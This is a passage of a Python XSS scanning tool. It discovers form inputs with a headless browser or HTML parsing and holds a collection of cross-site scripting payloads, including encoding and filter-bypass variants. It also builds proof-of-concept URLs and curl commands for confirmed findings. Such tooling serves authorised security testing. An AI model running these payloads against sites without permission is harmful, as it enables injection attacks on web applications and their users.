
#!/usr/bin/env python3
"""
Advanced XSS scanning script with headless browser support:
- Automatic input discovery using headless browser (Playwright)
- JavaScript execution and dynamic content extraction
- Real form field detection (visible inputs only)
- Proper handling of HTTP errors and validation responses
- Content-Type checks (JSON vs HTML) to avoid false positives
- Escaped vs raw checks and URL-decoded checks
- CONFIRMED only when execution is plausible
- POC generation (GET URL or curl for POST JSON)
- Screenshots for confirmed findings
- Results saved to results.json and raw logs saved under logs/
- delay option, quick/full modes, and safe defaults

Run: python3 xss_scanner.py --url https://example.com/page --mode quick
Or: python3 xss_scanner.py --input endpoints.json --mode quick (legacy mode)
"""


import requests
from bs4 import BeautifulSoup
import html as html_lib
import urllib.parse
import time
import json
import argparse
import os
import re
from typing import List, Dict, Optional
import base64

try:
    from playwright.sync_api import sync_playwright, TimeoutError as PlaywrightTimeoutError
    PLAYWRIGHT_AVAILABLE = True
except ImportError:
    PLAYWRIGHT_AVAILABLE = False
    print("Warning: Playwright not installed. Install with: pip install playwright && playwright install chromium")

# --- Configuration defaults ---
DEFAULT_DELAY = 0.2      # default delay between requests to avoid rate limits
LOG_DIR = 'logs'
RESULTS_FILE = 'results.json'
SCAN_COUNTER_FILE = os.path.join('logs', 'scan_counter.txt')
TIMEOUT = 10

# Comprehensive XSS payload set - covers multiple contexts and bypass techniques
DEFAULT_PAYLOADS = [
    # Basic script tags
    "<script>alert(1)</script>",
    "<script>alert(String.fromCharCode(88,83,83))</script>",
    "<ScRiPt>alert(1)</ScRiPt>",
    "<SCRIPT>alert(1)</SCRIPT>",
    
    # Image with onerror
    '"><img src=x onerror=alert(1)>',
    '"><img src=x onerror="alert(1)">',
    '"><img src=x onerror=\'alert(1)\'>',
    '<img src=x onerror=alert(1)>',
    
    # SVG with onload
    "'><svg/onload=alert(1)>",
    '"><svg/onload=alert(1)>',
    '<svg/onload=alert(1)>',
    '<svg onload=alert(1)>',
    
    # Event handlers in attributes
    '" onerror=alert(1) x="',
    "' onerror=alert(1) x='",
    '" onfocus=alert(1) autofocus="',
    "' onfocus=alert(1) autofocus='",
    '" onmouseover=alert(1) x="',
    '" onclick=alert(1) x="',
    
    # Breaking out of contexts
    '"><script>alert(1)</script>',
    "'><script>alert(1)</script>",
    '</script><script>alert(1)</script>',
    
    # JavaScript protocol
    "javascript:alert(1)",
    "javascript:alert(String.fromCharCode(88,83,83))",
    "JaVaScRiPt:alert(1)",
    
    # HTML entities and encoding
    "<img src=x onerror=&#97;&#108;&#101;&#114;&#116;&#40;&#49;&#41;>",
    "<svg onload=alert&#40;1&#41;>",
    
    # With base64 encoding concept (for testing filters)
    "<iframe src=javascript:alert(1)>",
    "<body onload=alert(1)>",
    
    # Polyglot payloads (work in multiple contexts)
    "'\"><script>alert(1)</script>",
    '"><img src=x onerror=alert`1`>',
    "'><svg/onload=alert`1`>",
    
    # Event handlers without quotes
    "onerror=alert(1)",
    "onfocus=alert(1) autofocus",
    "onmouseover=alert(1)",
    
    # HTML5 event handlers
    "<video><source onerror=alert(1)>",
    "<audio src=x onerror=alert(1)>",
    "<details open ontoggle=alert(1)>",
    
    # Form events
    "<form><button formaction=javascript:alert(1)>",
    "<input type=image src=x onerror=alert(1)>",
    
    # CSS-based (if reflected in style)
    "<style>@import'javascript:alert(1)';</style>",
    "<link rel=stylesheet href=javascript:alert(1)>",
    
    # Mixed case and obfuscation
    "<ScRiPt>prompt`1`</ScRiPt>",
    "<iMg SrC=x OnErRoR=alert(1)>",
    
    # Without closing tags (some filters check for closing)
    "<script>alert(1)",
    "<img src=x onerror=alert(1)",
    
    # Using String.fromCharCode
    "<script>eval(String.fromCharCode(97,108,101,114,116,40,49,41))</script>",
    
    # Using eval and atob
    "<script>eval(atob('YWxlcnQoMSk='))</script>",  # alert(1) base64
    
    # Event delegation bypass
    "<div onmouseover=alert(1)>test</div>",
    "<marquee onstart=alert(1)>",
    
    # SVG advanced
    "<svg><animatetransform onbegin=alert(1)>",
    "<svg><animate onbegin=alert(1)>",
]

# Blacklist for filtering unwanted field names
BLACKLIST = ["children", "props", "color", "margin", "width", "scale", "right", 
             "background", "__next_f", "404", "n10", "n12", "style", "class", 
             "id", "type", "value", "placeholder"]

# -----------------------------
def ensure_dirs():
    os.makedirs(LOG_DIR, exist_ok=True)

def get_next_scan_number():
    """Get the next scan number, incrementing from the last scan."""
    ensure_dirs()
    
    if os.path.isfile(SCAN_COUNTER_FILE):
        try:
            with open(SCAN_COUNTER_FILE, 'r', encoding='utf-8') as f:
                counter = int(f.read().strip())
        except (ValueError, IOError):
            counter = 0
    else:
        counter = 0
    
    # Increment and save
    counter += 1
    with open(SCAN_COUNTER_FILE, 'w', encoding='utf-8') as f:
        f.write(str(counter))
    
    return counter

def save_results(results):
    # Filter to show only successful results (CONFIRMED, POTENTIAL, ESCAPED)
    # Exclude REJECTED results
    filtered_results = [
        r for r in results 
        if r.get('result') in ['CONFIRMED', 'POTENTIAL', 'ESCAPED']
    ]
    with open(RESULTS_FILE, 'w', encoding='utf-8') as f:
        json.dump(filtered_results, f, indent=2, ensure_ascii=False)

def save_successful_logs(results, scan_number):
    """
    Save successful results (CONFIRMED, POTENTIAL, ESCAPED) to separate numbered log files.
    Each result type (CONFIRMED, POTENTIAL, ESCAPED) gets its own file.
    Files are numbered: scan_1_confirmed.json, scan_1_potential.json, scan_1_escaped.json
    """
    successful_results = [
        r for r in results 
        if r.get('result') in ['CONFIRMED', 'POTENTIAL', 'ESCAPED']
    ]
    
    if not successful_results:
        return
    
    ensure_dirs()
    
    # Group results by type
    confirmed_results = [r for r in successful_results if r.get('result') == 'CONFIRMED']
    potential_results = [r for r in successful_results if r.get('result') == 'POTENTIAL']
    escaped_results = [r for r in successful_results if r.get('result') == 'ESCAPED']
    
    # Save each result type to separate file
    saved_files = []
    
    # Save CONFIRMED results
    if confirmed_results:
        confirmed_data = {
            "scan_number": scan_number,
            "scan_type": "CONFIRMED",
            "total_findings": len(confirmed_results),
            "timestamp": time.strftime("%Y-%m-%d %H:%M:%S"),
            "findings": []
        }
        for result in confirmed_results:
            evidence = result.get('evidence', {})
            if isinstance(evidence, dict):
                evidence_info = evidence
            else:
                # Legacy format - convert to new format
                evidence_info = {
                    "description": "Payload found in response - XSS CONFIRMED",
                    "snippet": str(evidence) if evidence else "",
                    "location": "HTML response"
                }
            
            log_entry = {
                "confidence": result.get('confidence'),
                "endpoint": result.get('endpoint'),
                "parameter": result.get('param'),
                "payload": result.get('payload'),
                "evidence": {
                    "description": evidence_info.get('description', ''),
                    "location": evidence_info.get('location', ''),
                    "context": evidence_info.get('context', ''),
                    "snippet": evidence_info.get('snippet', ''),
                    "exploitability": evidence_info.get('exploitability', ''),
                    "details": evidence_info.get('details', {})
                },
                "poc": result.get('poc', '')
            }
            confirmed_data["findings"].append(log_entry)
        
        confirmed_file = os.path.join(LOG_DIR, f'scan_{scan_number}_confirmed.json')
        with open(confirmed_file, 'w', encoding='utf-8') as f:
            json.dump(confirmed_data, f, indent=2, ensure_ascii=False)
        saved_files.append(confirmed_file)
    
    # Save POTENTIAL results
    if potential_results:
        potential_data = {
            "scan_number": scan_number,
            "scan_type": "POTENTIAL",
            "total_findings": len(potential_results),
            "timestamp": time.strftime("%Y-%m-%d %H:%M:%S"),
            "findings": []
        }
        for result in potential_results:
            evidence = result.get('evidence', {})
            if isinstance(evidence, dict):
                evidence_info = evidence
            else:
                # Legacy format - convert to new format
                evidence_info = {
                    "description": "Payload reflection detected",
                    "snippet": str(evidence) if evidence else "",
                    "location": "HTML response"
                }
            
            log_entry = {
                "confidence": result.get('confidence'),
                "endpoint": result.get('endpoint'),
                "parameter": result.get('param'),
                "payload": result.get('payload'),
                "evidence": {
                    "description": evidence_info.get('description', ''),
                    "location": evidence_info.get('location', ''),
                    "context": evidence_info.get('context', ''),
                    "snippet": evidence_info.get('snippet', ''),
                    "exploitability": evidence_info.get('exploitability', ''),
                    "details": evidence_info.get('details', {})
                },
                "poc": result.get('poc', '')
            }
            potential_data["findings"].append(log_entry)
        
        potential_file = os.path.join(LOG_DIR, f'scan_{scan_number}_potential.json')
        with open(potential_file, 'w', encoding='utf-8') as f:
            json.dump(potential_data, f, indent=2, ensure_ascii=False)
        saved_files.append(potential_file)
    
    # Save ESCAPED results
    if escaped_results:
        escaped_data = {
            "scan_number": scan_number,
            "scan_type": "ESCAPED",
            "total_findings": len(escaped_results),
            "timestamp": time.strftime("%Y-%m-%d %H:%M:%S"),
            "findings": []
        }
        for result in escaped_results:
            evidence = result.get('evidence', {})
            if isinstance(evidence, dict):
                evidence_info = evidence
            else:
                # Legacy format - convert to new format
                evidence_info = {
                    "description": "Payload found but escaped",
                    "snippet": str(evidence) if evidence else "",
                    "location": "HTML content (escaped)"
                }
            
            log_entry = {
                "confidence": result.get('confidence'),
                "endpoint": result.get('endpoint'),
                "parameter": result.get('param'),
                "payload": result.get('payload'),
                "evidence": {
                    "description": evidence_info.get('description', ''),
                    "location": evidence_info.get('location', ''),
                    "context": evidence_info.get('context', ''),
                    "snippet": evidence_info.get('snippet', ''),
                    "exploitability": evidence_info.get('exploitability', ''),
                    "details": evidence_info.get('details', {})
                },
                "poc": result.get('poc', '')
            }
            escaped_data["findings"].append(log_entry)
        
        escaped_file = os.path.join(LOG_DIR, f'scan_{scan_number}_escaped.json')
        with open(escaped_file, 'w', encoding='utf-8') as f:
            json.dump(escaped_data, f, indent=2, ensure_ascii=False)
        saved_files.append(escaped_file)
    
    # Print saved files
    if saved_files:
        print(f"\n📝 Logs saved (Scan #{scan_number}):")
        for file_path in saved_files:
            print(f"   - {file_path}")

def log_request(idx, method, url, req_headers, req_body, resp_status, resp_headers, resp_body):
    # Logging disabled as requested
    pass

def make_poc_get(url):
    return url  # URL-encoded already upstream

def make_poc_post_curl(url, headers, json_body):
    # Build a curl command that reproduces the POST JSON request (for POC)
    hdrs = ''
    for k, v in headers.items():
        hdrs += f" -H {sh_escape(k + ': ' + v)}"
    body = json.dumps(json_body, ensure_ascii=False)
    curl = f"curl -s -k -X POST {hdrs} -d {sh_escape(body)} {sh_escape(url)}"
    return curl

def sh_escape(s):
    # Simple single-quote shell escape for curl usage
    if "'" in s:
        return '"' + s.replace('"', '\\"') + '"'
    return "'" + s + "'"


def unescape_json_html(json_string: str) -> str:
    """Unescape HTML entities in JSON string (\\\", \\n, \\t, etc.)"""
    if not json_string:
        return json_string
    
    # Replace escaped sequences
    json_string = json_string.replace('\\"', '"')
    json_string = json_string.replace('\\n', '\n')
    json_string = json_string.replace('\\t', '\t')
    json_string = json_string.replace('\\r', '\r')
    json_string = json_string.replace('\\\\', '\\')
    
    return json_string


def parse_cookie_string(cookie_str: str) -> Dict[str, str]:
    """
    Parse cookie string like "token=abc123; session=xyz" into dict.
    Returns dict of cookie name-value pairs.
    """
    cookies = {}
    if not cookie_str:
        return cookies
    
    # Split by semicolon
    parts = cookie_str.split(';')
    for part in parts:
        part = part.strip()
        if '=' in part:
            key, value = part.split('=', 1)
            cookies[key.strip()] = value.strip()
    
    return cookies


def parse_header_string(header_str: str) -> Dict[str, str]:
    """
    Parse header string like "Authorization: Bearer TOKEN" into dict.
    Returns dict of header name-value pairs.
    Supports multiple headers separated by semicolon or comma.
    """
    headers = {}
    if not header_str:
        return headers
    
    # Support both semicolon and comma as separators
    # First try semicolon, if not found try comma
    if ';' in header_str:
        parts = header_str.split(';')
    else:
        parts = header_str.split(',')
    
    for part in parts:
        part = part.strip()
        if ':' in part:
            key, value = part.split(':', 1)
            headers[key.strip()] = value.strip()
    
    return headers


def extract_inputs_with_playwright(url: str, verify_ssl: bool = True, wait_timeout: int = 30000, cookies: Optional[Dict[str, str]] = None, headers: Optional[Dict[str, str]] = None) -> Dict:
    """
    Extract real input fields using headless browser (Playwright).
    Waits for page load, executes JS, filters visible fields only.
    Returns dict with url and inputs list.
    """
    if not PLAYWRIGHT_AVAILABLE:
        return {"url": url, "inputs": []}
    
    inputs_list = []
    
    try:
        with sync_playwright() as p:
            # Launch browser
            browser = p.chromium.launch(headless=True)
            
            # Prepare context options
            context_options = {"ignore_https_errors": not verify_ssl}
            
            # Add extra HTTP headers if provided
            if headers:
                context_options["extra_http_headers"] = headers
            
            # Add cookies if provided
            if cookies:
                context = browser.new_context(**context_options)
                # Set cookies - need to convert to list of dicts for Playwright
                cookie_list = []
                for name, value in cookies.items():
                    cookie_list.append({
                        "name": name,
                        "value": value,
                        "url": url
                    })
                context.add_cookies(cookie_list)
            else:
                context = browser.new_context(**context_options)
            
            page = context.new_page()
            
            try:
                # Navigate and wait for network idle
                print(f"Loading page: {url}")
                page.goto(url, wait_until="networkidle", timeout=wait_timeout)
            except PlaywrightTimeoutError:
                # If networkidle fails, wait additional 5 seconds
                print("Network idle timeout, waiting additional 5 seconds...")
                time.sleep(5)
            
            # Check if response is JSON with HTML inside
            try:
                response = page.content()
                if response.strip().startswith('{') or response.strip().startswith('['):
                    try:
                        json_data = json.loads(response)
                        # Try to find HTML in JSON values
                        html_content = None
                        if isinstance(json_data, dict):
                            for key, value in json_data.items():
                                if isinstance(value, str) and ('<html' in value.lower() or '<div' in value.lower()):
                                    html_content = unescape_json_html(value)
                                    break
                        if html_content:
                            print("Found HTML in JSON response, using unescaped version")
                            # Inject HTML into page for parsing
                            page.evaluate(f"document.body.innerHTML = {json.dumps(html_content)}")
                    except:
                        pass
            except:
                pass
            
            # Extract inputs using JavaScript
            inputs_js = """
            () => {
                const inputs = [];
                const selectors = 'input, textarea, select, [role="textbox"], [contenteditable="true"]';
                const elements = document.querySelectorAll(selectors);
                
                elements.forEach((el, idx) => {
                    try {
                        // Check visibility
                        const rect = el.getBoundingClientRect();
                        const isVisible = (
                            (el.offsetWidth > 0 && el.offsetHeight > 0) || 
                            rect.width > 0 && rect.height > 0 ||
                            el.getClientRects().length > 0
                        );
                        
                        const name = el.getAttribute('name') || el.getAttribute('id') || '';
                        const hasNameOrPlaceholder = name || el.getAttribute('placeholder');
                        
                        // Skip if not visible and no name/placeholder
                        if (!isVisible && !hasNameOrPlaceholder) {
                            return;
                        }
                        
                        // Get form action if exists
                        let formAction = '';
                        let formMethod = 'GET';
                        if (el.form) {
                            formAction = el.form.action || '';
                            formMethod = (el.form.method || 'GET').toUpperCase();
                        }
                        
                        // Generate unique selector
                        let selector = '';
                        if (name) {
                            const nameAttr = el.getAttribute('name');
                            if (nameAttr) {
                                selector = `${el.tagName.toLowerCase()}[name="${nameAttr}"]`;
                            } else {
                                selector = `#${el.getAttribute('id')}`;
                            }
                        } else {
                            selector = `${el.tagName.toLowerCase()}:nth-of-type(${Array.from(el.parentElement.children).indexOf(el) + 1})`;
                        }
                        
                        const inputData = {
                            selector: selector,
                            tag: el.tagName.toLowerCase(),
                            name: el.getAttribute('name') || '',
                            id: el.getAttribute('id') || '',
                            placeholder: el.getAttribute('placeholder') || '',
                            type: el.getAttribute('type') || el.tagName.toLowerCase(),
                            formAction: formAction,
                            formMethod: formMethod,
                            visible: isVisible,
                            outerHTML: el.outerHTML.substring(0, 200) // Truncated
                        };
                        
                        inputs.push(inputData);
                    } catch (e) {
                        // Skip element on error
                    }
                });
                
                return inputs;
            }
            """
            
            raw_inputs = page.evaluate(inputs_js)
            
            # Filter inputs using blacklist
            for inp in raw_inputs:
                field_name = inp.get('name') or inp.get('id') or ''
                field_lower = field_name.lower()
                
                # Skip if in blacklist
                if any(blacklisted in field_lower for blacklisted in BLACKLIST):
                    continue
                
                # Skip if no meaningful identifier
                if not field_name and not inp.get('placeholder'):
                    continue
                
                # Add to list
                inputs_list.append({
                    "selector": inp.get('selector', ''),
                    "tag": inp.get('tag', ''),
                    "name": inp.get('name', ''),
                    "id": inp.get('id', ''),
                    "placeholder": inp.get('placeholder', ''),
                    "type": inp.get('type', ''),
                    "formAction": inp.get('formAction', ''),
                    "formMethod": inp.get('formMethod', 'GET')
                })
            
            # Remove duplicates based on selector
            seen_selectors = set()
            unique_inputs = []
            for inp in inputs_list:
                sel = inp.get('selector', '')
                if sel and sel not in seen_selectors:
                    seen_selectors.add(sel)
                    unique_inputs.append(inp)
                elif not sel:
                    # For inputs without selector, use name+id combo
                    key = f"{inp.get('name')}_{inp.get('id')}"
                    if key not in seen_selectors:
                        seen_selectors.add(key)
                        unique_inputs.append(inp)
            
            browser.close()
            
            print(f"Discovered {len(unique_inputs)} unique input fields using Playwright")
            return {"url": url, "inputs": unique_inputs}
            
    except Exception as e:
        print(f"Error using Playwright: {str(e)}")
        import traceback
        traceback.print_exc()
        return {"url": url, "inputs": []}


def extract_params_from_javascript(script_text: str) -> List[str]:
    """
    Extract parameter names from JavaScript code focusing on form-related and API parameters only.
    Filters out CSS properties, DOM properties, and other non-input related values.
    """
    params = set()
    
    # List of non-useful keywords to filter (CSS, DOM, common JS properties)
    exclude_keywords = {
        # JavaScript keywords
        'var', 'let', 'const', 'function', 'return', 'if', 'else', 'for', 'while', 
        'true', 'false', 'null', 'undefined', 'this', 'self', 'window', 'document',
        # HTTP/DOM common
        'url', 'urls', 'href', 'src', 'type', 'class', 'id', 'name', 'value',
        'method', 'get', 'post', 'put', 'delete', 'headers', 'response', 'status',
        'content', 'length', 'innerHTML', 'textContent', 'className', 'style',
        # CSS properties (common ones)
        'color', 'margin', 'padding', 'width', 'height', 'background', 'border',
        'display', 'position', 'top', 'left', 'right', 'bottom', 'font', 'size',
        'opacity', 'visibility', 'zIndex', 'overflow', 'flex', 'grid', 'align',
        # DOM events and properties
        'onclick', 'onchange', 'onload', 'event', 'target', 'currentTarget',
        'preventDefault', 'stopPropagation', 'addEventListener', 'removeEventListener',
        # Common variables
        'index', 'item', 'element', 'node', 'object', 'array', 'string', 'number',
        'bool', 'date', 'time', 'error', 'message', 'code', 'result', 'data',
        'json', 'text', 'html', 'xml', 'api', 'endpoint', 'path', 'route'
    }
    
    # 1) Extract from fetch/axios/XMLHttpRequest calls with body/data (most relevant)
    # Pattern: fetch(url, {body: {param: value}}) or axios.post(url, {param: value})
    fetch_patterns = re.findall(
        r'(?:fetch|axios\.(?:post|get|put|delete|patch)|XMLHttpRequest)[^}]*\{(?:[^}]*body|data|params)[^}]*["\']?(\w+)["\']?\s*[:=]',
        script_text, re.IGNORECASE | re.DOTALL
    )
    params.update([p for p in fetch_patterns if len(p) >= 3 and p.lower() not in exclude_keywords])
    
    # 2) Extract from FormData or form-related objects
    # Pattern: formData.append('param', value) or form.param or input.name
    form_patterns = re.findall(
        r'(?:formData|form|input|field)\.(?:append|name|id|get|set)\s*\([\'"]([^\'"]+)[\'"]|'
        r'(?:formData|form|input)\.(\w+)\s*[:=]|'
        r'\.append\s*\([\'"]([^\'"]+)[\'"]',
        script_text, re.IGNORECASE
    )
    for match in form_patterns:
        for group in match:
            if group and len(group) >= 3 and group.lower() not in exclude_keywords:
                params.add(group)
    
    # 3) Extract from object literals that look like API request bodies
    # Pattern: {param: value} but only in context of API calls
    # Look for patterns near fetch/axios/post/get
    api_context_patterns = re.findall(
        r'(?:fetch|axios|post|get|put|delete|patch)[^\{]*\{[^}]*["\']?(\w+)["\']?\s*[:=]\s*[^,}]',
        script_text, re.IGNORECASE | re.DOTALL
    )
    params.update([p for p in api_context_patterns if len(p) >= 3 and p.lower() not in exclude_keywords])
    
    # 4) Extract from form serialization or submission
    # Pattern: serialize(), getElementById('form').param, etc.
    form_submit_patterns = re.findall(
        r'(?:serialize|submit|getElementById|querySelector)[^)]*[\'"](\w+)[\'"]|'
        r'getElementById\([\'"]\w+[\'"]\)\.(\w+)',
        script_text, re.IGNORECASE
    )
    for match in form_submit_patterns:
        for group in match:
            if group and len(group) >= 3 and group.lower() not in exclude_keywords:
                params.add(group)
    
    # 5) Extract from input element references
    # Pattern: input.name, input.value, document.querySelector('input[name="param"]')
    input_patterns = re.findall(
        r'input\[[\'"]name[\'"]\s*===\s*[\'"](\w+)[\'"]|'
        r'input\[[\'"](\w+)[\'"]|'
        r'querySelector\([\'"].*name=[\'"](\w+)[\'"]',
        script_text, re.IGNORECASE
    )
    for match in input_patterns:
        for group in match:
            if group and len(group) >= 3 and group.lower() not in exclude_keywords:
                params.add(group)
    
    # Final filter: remove any remaining unwanted values
    filtered_params = []
    for p in params:
        p_lower = p.lower()
        # Skip if it's a CSS property, DOM property, or common JS variable
        if (p_lower not in exclude_keywords and 
            len(p) >= 3 and 
            not p_lower.startswith('on')):  # Skip event handlers like onclick
            filtered_params.append(p)
    
    return sorted(list(set(filtered_params)))


def convert_playwright_inputs_to_endpoints(playwright_result: Dict, base_url: str) -> List[Dict]:
    """
    Convert Playwright inputs result to endpoints format.
    Groups inputs by form action/method or creates GET/POST endpoints.
    """
    endpoints = []
    base_url_parsed = urllib.parse.urlparse(base_url)
    current_path = base_url_parsed.path or '/'
    
    # Group inputs by form action
    form_groups = {}
    standalone_params = []
    
    for inp in playwright_result.get('inputs', []):
        form_action = inp.get('formAction', '')
        form_method = inp.get('formMethod', 'GET').upper()
        param_name = inp.get('name') or inp.get('id') or ''
        
        if not param_name:
            continue
        
        if form_action:
            key = f"{form_method}:{form_action}"
            if key not in form_groups:
                form_groups[key] = {
                    'method': form_method,
                    'action': form_action,
                    'params': []
                }
            if param_name not in form_groups[key]['params']:
                form_groups[key]['params'].append(param_name)
        else:
            if param_name not in standalone_params:
                standalone_params.append(param_name)
    
    # Create endpoints from form groups
    for group_key, group_data in form_groups.items():
        action_url = group_data['action']
        if action_url and not action_url.startswith('http'):
            action_url = urllib.parse.urljoin(base_url, action_url)
        elif not action_url:
            action_url = base_url
        
        endpoint_path = urllib.parse.urlparse(action_url).path or '/'
        
        # Determine content type
        if group_data['method'] == 'POST':
            content_type = 'application/json'
        else:
            content_type = 'text/html'
        
        endpoint = {
            "path": endpoint_path,
            "method": group_data['method'],
            "content_type": content_type,
            "params": group_data['params']
        }
        endpoints.append(endpoint)
        print(f"Discovered form from Playwright: {group_data['method']} {endpoint_path} with params: {group_data['params']}")
    
    # Create endpoints for standalone inputs
    if standalone_params:
        endpoint_get = {
            "path": current_path,
            "method": "GET",
            "content_type": "text/html",
            "params": standalone_params
        }
        endpoints.append(endpoint_get)
        print(f"Discovered standalone inputs (GET) from Playwright: {endpoint_get['path']} with params: {standalone_params}")
        
        endpoint_post = {
            "path": current_path,
            "method": "POST",
            "content_type": "application/json",
            "params": standalone_params
        }
        endpoints.append(endpoint_post)
        print(f"Discovered standalone inputs (POST) from Playwright: {endpoint_post['path']} with params: {standalone_params}")
    
    return endpoints


def discover_inputs_from_page(url: str, session: requests.Session, verify_ssl: bool = True, use_browser: bool = True, cookies: Optional[Dict[str, str]] = None, headers: Optional[Dict[str, str]] = None) -> List[Dict]:
    """
    Discover inputs automatically from a web page:
    - Option 1 (use_browser=True): Use Playwright for JavaScript execution and real field extraction
    - Option 2 (use_browser=False): Fallback to static HTML parsing
    - Extract query parameters from links on the page
    - Return list of endpoints in the same format as endpoints_user.json
    """
    # Try Playwright first if requested and available
    if use_browser and PLAYWRIGHT_AVAILABLE:
        print("Using Playwright for input discovery...")
        if cookies:
            print(f"Using cookies: {', '.join(cookies.keys())}")
        if headers:
            print(f"Using headers: {', '.join(headers.keys())}")
        playwright_result = extract_inputs_with_playwright(url, verify_ssl=verify_ssl, cookies=cookies, headers=headers)
        
        # Save discovered inputs to JSON file
        inputs_file = os.path.join(LOG_DIR, 'discovered_inputs.json')
        with open(inputs_file, 'w', encoding='utf-8') as f:
            json.dump(playwright_result, f, indent=2, ensure_ascii=False)
        print(f"Discovered inputs saved to: {inputs_file}")
        
        # Convert to endpoints format
        endpoints = convert_playwright_inputs_to_endpoints(playwright_result, url)
        
        # Also check query parameters from URL
        base_url_parsed = urllib.parse.urlparse(url)
        if base_url_parsed.query:
            qs_params = urllib.parse.parse_qs(base_url_parsed.query, keep_blank_values=True)
            meaningful_params = [p for p in qs_params.keys() 
                               if len(p) >= 2 and p.lower() not in ['utm_source', 'utm_medium', 'utm_campaign', 'ref', 'source']]
            if meaningful_params:
                endpoint = {
                    "path": base_url_parsed.path or '/',
                    "method": "GET",
                    "content_type": "text/html",
                    "params": meaningful_params
                }
                endpoints.append(endpoint)
                print(f"Discovered GET endpoint from URL query: {endpoint['path']} with params: {meaningful_params}")
        
        return endpoints if endpoints else []
    
    # Fallback to static HTML parsing
    print("Using static HTML parsing (Playwright not available or disabled)...")
    endpoints = []
    all_discovered_params = set()
    
    try:
        request_headers = {"User-Agent": "xss-scanner-fixed/1.0", "Accept": "text/html,application/xhtml+xml,*/*"}
        # Merge custom headers if provided
        if headers:
            request_headers.update(headers)
        # Add cookies to session if provided
        if cookies:
            for name, value in cookies.items():
                session.cookies.set(name, value)
        response = session.get(url, headers=request_headers, timeout=TIMEOUT, verify=verify_ssl)
        if response.status_code != 200:
            print(f"Warning: Got status {response.status_code} when fetching page")
            return endpoints
        
        soup = BeautifulSoup(response.text, 'html.parser')
        base_url_parsed = urllib.parse.urlparse(url)
        base_url = f"{base_url_parsed.scheme}://{base_url_parsed.netloc}"
        
        # 1) Discover forms
        forms = soup.find_all('form')
        for form in forms:
            form_action = form.get('action', '')
            form_method = form.get('method', 'GET').upper()
            
            # Build full URL
            if form_action:
                if form_action.startswith('http'):
                    form_url = form_action
                else:
                    form_url = urllib.parse.urljoin(base_url, form_action)
            else:
                form_url = url
            
            # Extract all input fields
            params = []
            
            # Input fields (text, password, hidden, email, search, etc.)
            inputs = form.find_all(['input', 'textarea', 'select'])
            for inp in inputs:
                inp_type = inp.get('type', 'text').lower()
                inp_name = inp.get('name') or inp.get('id')
                
                # Skip submit buttons, but include hidden fields
                if inp_type in ['submit', 'button', 'reset', 'image']:
                    continue
                
                if inp_name:
                    # Remove duplicates
                    if inp_name not in params:
                        params.append(inp_name)
                        all_discovered_params.add(inp_name)
            
            if params:
                # Determine content type from form enctype
                enctype = form.get('enctype', '').lower()
                if 'multipart/form-data' in enctype:
                    content_type = 'multipart/form-data'
                elif form_method == 'POST':
                    content_type = 'application/x-www-form-urlencoded'  # default for forms
                else:
                    content_type = 'text/html'  # GET forms
                
                endpoint = {
                    "path": urllib.parse.urlparse(form_url).path or '/',
                    "method": form_method,
                    "content_type": content_type,
                    "params": params
                }
                endpoints.append(endpoint)
                print(f"Discovered form: {form_method} {endpoint['path']} with params: {params}")
        
        # 2) Discover query parameters from links on the page (only useful ones)
        links = soup.find_all('a', href=True)
        query_params_set = set()
        for link in links:
            href = link.get('href', '')
            if href:
                # Resolve relative URLs
                if not href.startswith('http'):
                    href = urllib.parse.urljoin(base_url, href)
                
                # Parse query string
                parsed = urllib.parse.urlparse(href)
                if parsed.query:
                    qs_params = urllib.parse.parse_qs(parsed.query, keep_blank_values=True)
                    # Only keep meaningful parameter names (filter out common non-input params)
                    meaningful_params = [p for p in qs_params.keys() 
                                       if len(p) >= 2 and p.lower() not in ['utm_source', 'utm_medium', 'utm_campaign', 'ref', 'source']]
                    query_params_set.update(meaningful_params)
                    all_discovered_params.update(meaningful_params)
        
        # Also check current URL's query parameters
        if base_url_parsed.query:
            qs_params = urllib.parse.parse_qs(base_url_parsed.query, keep_blank_values=True)
            meaningful_params = [p for p in qs_params.keys() 
                               if len(p) >= 2 and p.lower() not in ['utm_source', 'utm_medium', 'utm_campaign', 'ref', 'source']]
            query_params_set.update(meaningful_params)
            all_discovered_params.update(meaningful_params)
        
        # 3) Extract ONLY from input/textarea/select elements (not all elements)
        # Focus on form fields that aren't already captured in forms
        standalone_inputs = soup.find_all(['input', 'textarea', 'select'])
        standalone_params = []
        for inp in standalone_inputs:
            # Skip if it's already inside a form (will be captured by form discovery)
            if inp.find_parent('form'):
                continue
            inp_name = inp.get('name') or inp.get('id')
            inp_type = inp.get('type', 'text').lower()
            # Skip submit buttons
            if inp_type not in ['submit', 'button', 'reset', 'image'] and inp_name and len(inp_name) >= 2:
                standalone_params.append(inp_name)
                all_discovered_params.add(inp_name)
        
        # If we found standalone inputs (not in forms), create an endpoint for them
        # These are likely submitted via JavaScript (fetch/axios) or need to be tested
        if standalone_params:
            # Remove duplicates while preserving order
            unique_standalone = []
            seen = set()
            for p in standalone_params:
                if p not in seen:
                    unique_standalone.append(p)
                    seen.add(p)
            
            # Check if there's already an endpoint for this path with similar params
            current_path = base_url_parsed.path or '/'
            path_exists = False
            for existing_ep in endpoints:
                if existing_ep['path'] == current_path:
                    # Merge params
                    existing_ep['params'] = list(set(existing_ep['params'] + unique_standalone))
                    path_exists = True
                    break
            
            if not path_exists:
                # Create both GET and POST endpoints for standalone inputs
                # They might be submitted via JavaScript
                endpoint_get = {
                    "path": base_url_parsed.path or '/',
                    "method": "GET",
                    "content_type": "text/html",
                    "params": unique_standalone
                }
                endpoints.append(endpoint_get)
                print(f"Discovered standalone inputs (GET): {endpoint_get['path']} with params: {unique_standalone}")
                
                # Also create POST endpoint as they might be submitted via fetch/axios
                endpoint_post = {
                    "path": base_url_parsed.path or '/',
                    "method": "POST",
                    "content_type": "application/json",
                    "params": unique_standalone
                }
                endpoints.append(endpoint_post)
                print(f"Discovered standalone inputs (POST): {endpoint_post['path']} with params: {unique_standalone}")
        
        # 4) Extract parameters from JavaScript code (form-related only)
        scripts = soup.find_all('script')
        js_params_all = set()
        fetch_endpoints = []
        
        for script in scripts:
            script_text = script.string or ''
            if not script_text:
                # Check for inline script in src
                if script.get('src'):
                    continue  # Skip external scripts for now
            
            # Extract parameters from JavaScript (filtered to form/API related)
            js_params = extract_params_from_javascript(script_text)
            js_params_all.update(js_params)
            all_discovered_params.update(js_params)
            
            # Look for fetch/axios/XMLHttpRequest endpoints
            # Pattern: fetch('/api/endpoint', {method: 'POST', body: {...}})
            fetch_patterns = re.findall(
                r'(?:fetch|axios\.(?:post|get|put|delete)|XMLHttpRequest)[\s\(]+["\']([^\'"]+)["\']',
